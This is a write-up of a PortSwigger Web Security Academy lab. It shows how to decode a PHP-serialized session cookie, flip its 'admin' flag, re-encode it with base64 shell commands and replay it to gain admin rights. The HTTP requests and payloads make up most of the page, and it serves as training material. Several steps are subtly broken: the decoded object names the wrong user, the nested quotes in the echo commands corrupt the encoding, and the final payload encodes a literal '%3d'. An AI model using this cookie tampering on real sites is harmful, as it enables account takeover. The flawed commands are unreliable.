---
title: "Editing Serialized Objects | PortSwigger"
description: >-
  Editing Serialized Objects notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: box-open
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Editing Serialized Objects

### Modifying Serialized Objects

{% embed URL="https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-modifying-serialized-objects" %}

This lab uses a session mechanism based on **serialization** and presents a vulnerability that allows **privilege escalation**. /
The goal is to modify the serialized object stored in the session cookie to get admin privileges, then delete user **carlos**.

A user account is provided to start:

* **Identifier**: wiener
* **Password**: peter

**Observation initiale**

After authentication, a login request is sent:

```http
POST /login HTTP/2
Host: 0a66003e03add3bb824ef63c001200c9.web-security-academy.net
Cookie: session=
Content-Length: 30

username=wiener&password=peter
```

The server responds with a session cookie:

```http
Set-Cookie: session=Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czo1OiJhZG1pbiI7YjowO30%3d;
```

**Session cookie analysis**

The content of the cookie is encoded in Base64. /
Once decoded, you get a serialized PHP object:

```bash
O:4:"User":2:{s:8:"username";s:6:"carlos";s:5:"admin";b:0;}
```

This object contains:

* user name (`username`)
* an administrator privilege indicator (`admin`), defined in `false` (`b:0`)

```http
echo "O:4:"User":2:{s:8:"username";s:6:"carlos";s:5:"admin";b:0;}" | base64 ; echo
```

Recoding the object in Base64:

```bash
Tzo0OlVzZXI6Mjp7czo4OnVzZXJuYW1lO3M6NjpjYXJsb3M7czo1OmFkbWluO2I6MDt9Cg==
```

<figure><img src="../../.gitbook/assets/{1EF885D6-E36D-47F6-9A02-F243CDDEBB2B}.png" alt=""><figcaption></figcaption></figure>

**Modification of the serialized object**

The object can be changed on the client side before being returned to the server.

1. Change of username to **carlos**:
2. Activation of admin privileges by passing `admin` to `true`:

```bash
echo "O:4:"User":2:{s:8:"username";s:6:"carlos";s:5:"admin";b:1;}" | base64 ; echo
```

3. Recoding the object in Base64:

```bash
Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6ImNhcmxvcyI7czo1OiJhZG1pbiI7YjoxO30lM2Q=
```

**Exploitation**

The session cookie is replaced by the new modified value.

<figure><img src="../../.gitbook/assets/{073603FD-94B0-4ABC-9B2D-C2F823E76039}.png" alt=""><figcaption></figcaption></figure>
